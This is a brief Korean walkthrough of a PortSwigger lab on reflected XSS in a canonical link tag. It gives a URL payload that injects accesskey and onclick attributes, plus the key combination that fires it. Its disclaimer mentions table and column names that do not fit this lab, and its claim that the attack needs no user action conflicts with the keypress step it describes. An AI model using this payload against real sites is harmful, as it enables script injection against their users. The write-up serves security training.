# canonical link 태그 안의 Reflected XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

입력이 `<link rel=canonical href=...>` 태그에 들어간다. accesskey로 실행.

## 풀이

```
/?'accesskey='x'onclick='alert(1)
```

그 뒤 Alt+Shift+X(또는 OS별 accesskey 조합)를 누른다.

## 포인트

- 클릭 이벤트를 걸고 accesskey로 사용자 조작 없이 트리거.
